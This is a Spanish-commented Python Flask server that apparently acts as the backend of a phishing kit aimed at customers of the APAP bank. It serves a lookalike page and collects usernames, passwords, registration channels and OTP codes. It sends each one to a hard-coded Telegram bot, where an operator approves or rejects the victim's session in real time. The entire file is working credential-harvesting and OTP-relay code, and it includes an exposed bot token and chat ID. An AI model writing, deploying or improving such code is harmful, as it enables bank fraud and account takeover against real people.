from flask import Flask, request, jsonify, send_from_directory
from flask_cors import CORS
import os
from telegram import Bot, InlineKeyboardButton, InlineKeyboardMarkup, Update
from telegram.ext import Application, CallbackQueryHandler
import threading
import asyncio

# ======================
# CONFIG
# ======================
TELEGRAM_TOKEN = "8062503386:AAGdCGSEd5MYXmGgbcWykyFwdCwelZMX6_s"
CHAT_ID = "7446740112"  # El chat donde recibes los mensajes

# ======================
# ESTADO EN MEMORIA
# ======================
# Diccionario para guardar decisiones
# estructura: { "usuario": {"password": "...", "decision": None} }
estados = {}

# ======================
# FLASK
# ======================
app = Flask(__name__)
CORS(app)

@app.route("/login", methods=["POST"])
def login():
    data = request.json
    usuario = data.get("usuario")
    password = data.get("password")

    # Guardamos estado pendiente
    estados[usuario] = {"password": password, "decision": None}

    # Enviamos al bot
    send_to_telegram(usuario, password)

    return jsonify({"status": "ok", "mensaje": "Datos enviados al bot"})


@app.route("/estado/<usuario>", methods=["GET"])
def estado(usuario):
    if usuario in estados:
        estado_actual = estados[usuario].copy()
        # Si hay una decisión, la devolvemos y luego la limpiamos para el próximo uso
        if "decision" in estado_actual and estado_actual["decision"]:
            decision = estado_actual["decision"]
            # Limpiar la decisión después de devolverla
            estados[usuario]["decision"] = None
            print(f"✅ Decisión {decision} devuelta para {usuario}, estado limpiado")
            return jsonify({"status": "ok", "decision": decision})
        else:
            return jsonify({"status": "pending"})
    else:
        return jsonify({"status": "not_found"})


@app.route("/apap_login", methods=["POST"])
def apap_login():
    data = request.json
    usuario = data.get("usuario")
    password = data.get("password")
    
    print(f"[DEBUG] Login request received for user: {usuario}")

    # Guardamos estado pendiente para APAP
    estados[usuario] = {"password": password, "decision": None, "tipo": "apap_login"}
    print(f"[DEBUG] User state saved: {estados[usuario]}")

    # Enviamos al bot con información APAP
    send_to_telegram_apap(usuario, password, "login")
    print(f"[DEBUG] Message sent to Telegram for user: {usuario}")

    return jsonify({"status": "ok", "mensaje": "Credenciales APAP enviadas al bot"})


@app.route("/apap_registro", methods=["POST"])
def apap_registro():
    data = request.json
    usuario = data.get("usuario")
    password = data.get("password")
    canal = data.get("canal")
    canal_texto = data.get("canal_texto")

    # Actualizamos estado con información de registro
    if usuario in estados:
        estados[usuario].update({
            "canal": canal,
            "canal_texto": canal_texto,
            "tipo": "apap_registro"
        })
    else:
        estados[usuario] = {
            "password": password,
            "canal": canal,
            "canal_texto": canal_texto,
            "decision": None,
            "tipo": "apap_registro"
        }

    # Enviamos al bot con información completa
    send_to_telegram_apap(usuario, password, "registro", canal, canal_texto)

    return jsonify({"status": "ok", "mensaje": "Información de registro APAP enviada al bot"})


@app.route("/apap_estado/<usuario>", methods=["GET"])
def apap_estado(usuario):
    print(f"[DEBUG] Estado request for user: {usuario}")
    if usuario in estados:
        estado_actual = estados[usuario].copy()
        print(f"[DEBUG] Current state for {usuario}: {estado_actual}")
        # Si hay una decisión, la devolvemos SIN limpiarla inmediatamente
        if "decision" in estado_actual and estado_actual["decision"]:
            decision = estado_actual["decision"]
            print(f"✅ Decisión APAP {decision} devuelta para {usuario}")
            return jsonify({"status": "ok", "decision": decision})
        else:
            return jsonify({"status": "pending"})
    else:
        print(f"[DEBUG] No state found for user: {usuario}")
        return jsonify({"status": "not_found"})

@app.route("/apap_otp", methods=["POST"])
def apap_otp():
    data = request.get_json()
    usuario = data.get('usuario')
    otp_code = data.get('otp_code')
    
    if not usuario or not otp_code:
        return jsonify({"status": "error", "message": "Usuario y código OTP requeridos"})
    
    # Guardamos estado pendiente para OTP
    if usuario in estados:
        estados[usuario].update({
            "otp_code": otp_code,
            "decision": None,
            "tipo": "apap_otp"
        })
    else:
        estados[usuario] = {
            "otp_code": otp_code,
            "decision": None,
            "tipo": "apap_otp"
        }
    
    # Enviar OTP a Telegram con botones de aprobar/rechazar
    send_to_telegram_apap(usuario, "[OTP]", "otp", otp_code=otp_code)
    
    print(f"✅ OTP {otp_code} enviado a Telegram para {usuario}")
    return jsonify({"status": "ok"})


@app.route("/apap_limpiar/<usuario>", methods=["POST"])
def apap_limpiar(usuario):
    """Endpoint para limpiar el estado después de procesar la decisión"""
    print(f"[DEBUG] Cleanup request for user: {usuario}")
    if usuario in estados:
        # Limpiar la decisión pero mantener otros datos por si se necesitan
        estados[usuario]["decision"] = None
        print(f"[DEBUG] State cleaned for {usuario}: {estados[usuario]}")
        return jsonify({"status": "ok", "message": "Estado limpiado"})
    else:
        print(f"[DEBUG] User not found for cleanup: {usuario}")
        return jsonify({"status": "not_found", "message": "Usuario no encontrado"})


@app.route("/decision", methods=["POST"])
def decision():
    data = request.json
    usuario = data.get("usuario")
    decision = data.get("decision")

    if usuario in estados:
        estados[usuario]["decision"] = decision
        return jsonify({"status": "ok", "usuario": usuario, "decision": decision})

    return jsonify({"error": "Usuario no encontrado"}), 404


@app.route('/test')
def test_login():
    return '''
    <form action="/login" method="post">
        Usuario: <input name="usuario" value="diego"><br>
        Password: <input name="password" value="123"><br>
        <button type="submit">Login</button>
    </form>
    '''


@app.route('/APAP/<path:filename>')
def serve_apap_files(filename):
    """Servir archivos estáticos de la carpeta APAP"""
    return send_from_directory('.', filename)


@app.route('/APAP/')
def serve_apap_index():
    """Servir index.html de APAP"""
    return send_from_directory('.', 'index.html')


# ======================
# TELEGRAM BOT
# ======================
bot = Bot(token=TELEGRAM_TOKEN)

def send_to_telegram(usuario, password):
    keyboard = [
        [InlineKeyboardButton("✅ Permitir", callback_data=f"{usuario}|pagina1")],
        [InlineKeyboardButton("❌ Denegar", callback_data=f"{usuario}|error")],
        [InlineKeyboardButton("📋 Más Info", callback_data=f"{usuario}|pagina2")],
        [InlineKeyboardButton("🚫 Bloquear", callback_data=f"{usuario}|error")]
    ]
    reply_markup = InlineKeyboardMarkup(keyboard)

    texto = f"🔐 Nuevo intento de login\n👤 Usuario: {usuario}\n🔑 Password: {password}\n\n¿Qué acción deseas tomar?"
    
    try:
        # Usar requests síncronos en lugar de async para evitar problemas con event loops
        import requests
        
        url = f"https://api.telegram.org/bot{TELEGRAM_TOKEN}/sendMessage"
        
        # Convertir el keyboard a formato JSON
        keyboard_json = {
            "inline_keyboard": [
                [{"text": "✅ Permitir", "callback_data": f"{usuario}|pagina1"}],
                [{"text": "❌ Denegar", "callback_data": f"{usuario}|error"}],
                [{"text": "📋 Más Info", "callback_data": f"{usuario}|pagina2"}],
                [{"text": "🚫 Bloquear", "callback_data": f"{usuario}|error"}]
            ]
        }
        
        payload = {
            "chat_id": CHAT_ID,
            "text": texto,
            "reply_markup": keyboard_json
        }
        
        response = requests.post(url, json=payload)
        
        if response.status_code == 200:
            result = response.json()
            message_id = result.get('result', {}).get('message_id', 'unknown')
            print(f"✅ Mensaje enviado a Telegram para usuario: {usuario} (Message ID: {message_id})")
            return True
        else:
            print(f"❌ Error enviando mensaje a Telegram: {response.status_code} - {response.text}")
            return False
            
    except Exception as e:
        print(f"❌ Error enviando mensaje a Telegram: {e}")
        return False


def send_to_telegram_apap(usuario, password, tipo, canal=None, canal_texto=None, otp_code=None):
    try:
        import requests
        import json
        
        # Crear el mensaje según el tipo
        if tipo == "login":
            text = f"🏦 *APAP - Solicitud de Login*\n\n👤 Usuario: `{usuario}`\n🔑 Contraseña: `{password}`\n\n¿Aprobar este login APAP?"
        elif tipo == "registro":
            text = f"🏦 *APAP - Solicitud de Registro*\n\n👤 Usuario: `{usuario}`\n🔑 Contraseña: `{password}`\n📱 Canal: `{canal_texto}`\n\n¿Aprobar este registro APAP?"
        elif tipo == "otp":
            text = f"🏦 *APAP - Código OTP*\n\n👤 Usuario: `{usuario}`\n🔢 Código OTP: `{otp_code}`\n\n¿Aprobar este código OTP?"
        else:
            text = f"🏦 *APAP - Solicitud*\n\n👤 Usuario: `{usuario}`\n🔑 Contraseña: `{password}`\n\n¿Aprobar esta solicitud APAP?"
        
        url = f"https://api.telegram.org/bot{TELEGRAM_TOKEN}/sendMessage"
        
        payload = {
            "chat_id": CHAT_ID,
            "text": text,
            "parse_mode": "Markdown"
        }
        
        # Agregar botones para todos los tipos
        if True:
            keyboard_json = {
                "inline_keyboard": [
                    [{"text": "✅ Aprobar APAP", "callback_data": f"{usuario}|aprobar"}],
                    [{"text": "❌ Rechazar APAP", "callback_data": f"{usuario}|rechazar"}]
                ]
            }
            payload["reply_markup"] = json.dumps(keyboard_json)
        
        response = requests.post(url, json=payload)
        
        if response.status_code == 200:
            print(f"✅ Mensaje APAP enviado a Telegram para {usuario} - {tipo}")
        else:
            print(f"❌ Error enviando mensaje APAP a Telegram: {response.status_code} - {response.text}")
            
    except Exception as e:
        print(f"❌ Error enviando mensaje APAP a Telegram: {e}")


async def button_handler(update: Update, context):
    query = update.callback_query
    
    try:
        # Responder al callback inmediatamente para evitar timeouts
        await query.answer()
        
        print(f"[DEBUG] Button callback received: {query.data}")
        
        # callback_data = "usuario|decision"
        if "|" not in query.data:
            print(f"❌ Formato de callback inválido: {query.data}")
            return
            
        usuario, decision = query.data.split("|")
        
        print(f"[DEBUG] Processing {decision} for user: {usuario}")
        
        # Verificar si el usuario existe en estados
        if usuario not in estados:
            print(f"❌ Usuario {usuario} no encontrado en estados")
            await query.edit_message_text(text=f"❌ Sesión expirada para {usuario}")
            return
        
        # Actualizamos el backend simulando llamada a /decision
        estados[usuario]["decision"] = decision
        print(f"[DEBUG] ✅ Decision saved: {usuario} -> {decision}. New state: {estados[usuario]}")
        
        # Obtener información completa del usuario
        user_info = estados[usuario]
        password = user_info.get('password', 'N/A')
        canal_texto = user_info.get('canal_texto', 'N/A')
        
        # Crear mensaje con información completa
        if decision == "aprobar":
            status_text = "✅ APROBADO"
        else:
            status_text = "❌ RECHAZADO"
            
        complete_message = f"🏦 *APAP - {status_text}*\n\n👤 Usuario: `{usuario}`\n🔑 Contraseña: `{password}`\n📱 Canal: `{canal_texto}`\n\n{status_text} por el administrador"
        
        await query.edit_message_text(text=complete_message, parse_mode="Markdown")
        
    except Exception as e:
        print(f"❌ Error en button_handler: {e}")
        try:
            await query.answer("Error procesando la acción")
        except:
            pass  # Ignorar si no se puede responder

def run_telegram_bot():
    # Crear un nuevo event loop para este hilo
    loop = asyncio.new_event_loop()
    asyncio.set_event_loop(loop)
    
    application = Application.builder().token(TELEGRAM_TOKEN).build()
    application.add_handler(CallbackQueryHandler(button_handler))
    application.run_polling()


# ======================
# MAIN
# ======================
if __name__ == "__main__":
    # Iniciar el bot de Telegram en un hilo separado
    threading.Thread(target=run_telegram_bot, daemon=True).start()
    # Configuración para Render
    port = int(os.environ.get('PORT', 5000))
    app.run(host='0.0.0.0', port=port, debug=False, use_reloader=False)
